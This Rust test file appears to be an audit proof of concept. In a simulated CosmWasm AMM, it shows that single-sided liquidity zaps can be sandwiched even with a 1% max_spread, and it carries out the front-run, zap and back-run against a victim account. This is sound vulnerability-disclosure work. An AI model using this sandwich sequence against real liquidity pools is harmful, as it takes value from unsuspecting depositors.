//! SWP-H2: single-sided provide_liquidity has no manipulation-independent price bound.
//! The internal swap runs with `belief_price: None`, so `max_spread` only measures the
//! victim's own impact against the (already manipulated) spot price. A sandwich around the
//! zap is never detected and extracts value from the victim's swapped half.
use std::cell::RefCell;

use cosmwasm_std::{coin, Addr, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

const POOL_ID: &str = "o.whaleluna";
const POOL_RESERVE: u128 = 1_000_000_000; // 1e9 / 1e9
const ATTACK_SIZE: u128 = 500_000_000; // 5e8 uwhale front-run
const VICTIM_DEPOSIT: u128 = 20_000_000; // 2e7 uwhale single-sided

fn pool_fees() -> PoolFee {
    let zero = Fee { share: Decimal::zero() };
    PoolFee {
        protocol_fee: zero.clone(),
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: zero,
        extra_fees: vec![],
    }
}

fn bal(suite: &mut TestingSuite, addr: &Addr, denom: &str) -> u128 {
    let out = RefCell::new(0u128);
    suite.query_balance(&addr.to_string(), denom.to_string(), |r| {
        *out.borrow_mut() = r.unwrap().amount.u128();
    });
    out.into_inner()
}

fn setup() -> (TestingSuite, Addr, Addr, Addr) {
    let mut suite = TestingSuite::default_with_balances(
        vec![
            coin(10_000_000_000u128, "uwhale".to_string()),
            coin(10_000_000_000u128, "uluna".to_string()),
            coin(10_000u128, "uusd".to_string()),
            coin(100_000u128, "uom".to_string()),
        ],
        StargateMock::new("uom".to_string(), "8888".to_string()),
    );
    let lp_provider = suite.creator();
    let attacker = suite.senders[1].clone();
    let victim = suite.senders[2].clone();
    suite.instantiate_default().add_one_epoch().create_pool(
        &lp_provider,
        vec!["uwhale".to_string(), "uluna".to_string()],
        vec![6u8, 6u8],
        pool_fees(),
        PoolType::ConstantProduct,
        Some("whaleluna".to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| {
            r.unwrap();
        },
    );
    suite.provide_liquidity(
        &lp_provider,
        POOL_ID.to_string(),
        None,
        None,
        None,
        None,
        vec![coin(POOL_RESERVE, "uwhale"), coin(POOL_RESERVE, "uluna")],
        |r| {
            r.unwrap();
        },
    );
    (suite, lp_provider, attacker, victim)
}

/// Victim zaps VICTIM_DEPOSIT uwhale single-sided with a 1% max_spread, then immediately
/// withdraws (after the optional back-run). Returns victim value at the original 1:1 price.
fn victim_zap(suite: &mut TestingSuite, victim: &Addr) {
    suite.provide_liquidity(
        victim,
        POOL_ID.to_string(),
        None,
        None,
        Some(Decimal::percent(1)), // max_spread 1%
        None,
        vec![coin(VICTIM_DEPOSIT, "uwhale")],
        |r| {
            r.expect("single-sided zap with 1% max_spread must succeed even after the front-run");
        },
    );
}

fn victim_exit_value(suite: &mut TestingSuite, victim: &Addr, w0: u128, l0: u128) -> i128 {
    let lp_denom = suite.get_lp_denom(POOL_ID.to_string());
    let lp = bal(suite, victim, &lp_denom);
    assert!(lp > 0);
    suite.withdraw_liquidity(victim, POOL_ID.to_string(), vec![coin(lp, lp_denom)], |r| {
        r.unwrap();
    });
    let w1 = bal(suite, victim, "uwhale");
    let l1 = bal(suite, victim, "uluna");
    // value at the original 1:1 price, relative to the starting balances
    (w1 as i128 - w0 as i128) + (l1 as i128 - l0 as i128)
}

#[test]
fn scsi_swp_h2_single_sided_zap_sandwiched_despite_max_spread() {
    // ---------- control: same zap, no front-run ----------
    let (mut suite, _, _, victim) = setup();
    let (w0, l0) = (bal(&mut suite, &victim, "uwhale"), bal(&mut suite, &victim, "uluna"));
    victim_zap(&mut suite, &victim);
    let control_delta = victim_exit_value(&mut suite, &victim, w0, l0);
    let control_loss = -control_delta;
    println!(
        "CONTROL: victim zaps {VICTIM_DEPOSIT} uwhale and exits; value change at 1:1 = {control_delta} ({:.3}%)",
        control_loss as f64 * 100.0 / VICTIM_DEPOSIT as f64
    );

    // ---------- attack: front-run, zap, back-run ----------
    let (mut suite, _, attacker, victim) = setup();
    let (aw0, al0) = (bal(&mut suite, &attacker, "uwhale"), bal(&mut suite, &attacker, "uluna"));
    let (w0, l0) = (bal(&mut suite, &victim, "uwhale"), bal(&mut suite, &victim, "uluna"));

    // front-run: dump uwhale, depressing its price
    suite.swap(
        &attacker,
        "uluna".to_string(),
        None,
        Some(Decimal::percent(50)),
        None,
        POOL_ID.to_string(),
        vec![coin(ATTACK_SIZE, "uwhale")],
        |r| {
            r.unwrap();
        },
    );
    let luna_got = bal(&mut suite, &attacker, "uluna") - al0;
    println!("front-run: attacker sold {ATTACK_SIZE} uwhale for {luna_got} uluna");

    // victim's zap with max_spread 1% still succeeds at the manipulated price
    victim_zap(&mut suite, &victim);

    // back-run: attacker sells the uluna back
    suite.swap(
        &attacker,
        "uwhale".to_string(),
        None,
        Some(Decimal::percent(50)),
        None,
        POOL_ID.to_string(),
        vec![coin(luna_got, "uluna")],
        |r| {
            r.unwrap();
        },
    );
    let (aw1, al1) = (bal(&mut suite, &attacker, "uwhale"), bal(&mut suite, &attacker, "uluna"));
    let attacker_profit = (aw1 as i128 - aw0 as i128) + (al1 as i128 - al0 as i128);

    let attack_delta = victim_exit_value(&mut suite, &victim, w0, l0);
    let attack_loss = -attack_delta;
    println!(
        "ATTACK: victim value change at 1:1 = {attack_delta} ({:.3}% of deposit); attacker profit = {attacker_profit}",
        attack_loss as f64 * 100.0 / VICTIM_DEPOSIT as f64
    );
    println!(
        "extra victim loss caused by sandwich = {} ({:.3}% of deposit)",
        attack_loss - control_loss,
        (attack_loss - control_loss) as f64 * 100.0 / VICTIM_DEPOSIT as f64
    );

    // control: honest zap loses well under the 1% the user tolerated
    assert!(control_loss * 100 < VICTIM_DEPOSIT as i128, "control loss {control_loss}");
    // attack: the zap succeeded with max_spread 1%, yet the victim lost far more than 1%
    assert!(
        attack_loss * 100 > 5 * VICTIM_DEPOSIT as i128,
        "victim loss {attack_loss} should exceed 5% of the deposit"
    );
    // and the sandwicher profits
    assert!(attacker_profit > 0, "attacker profit {attacker_profit}");
}
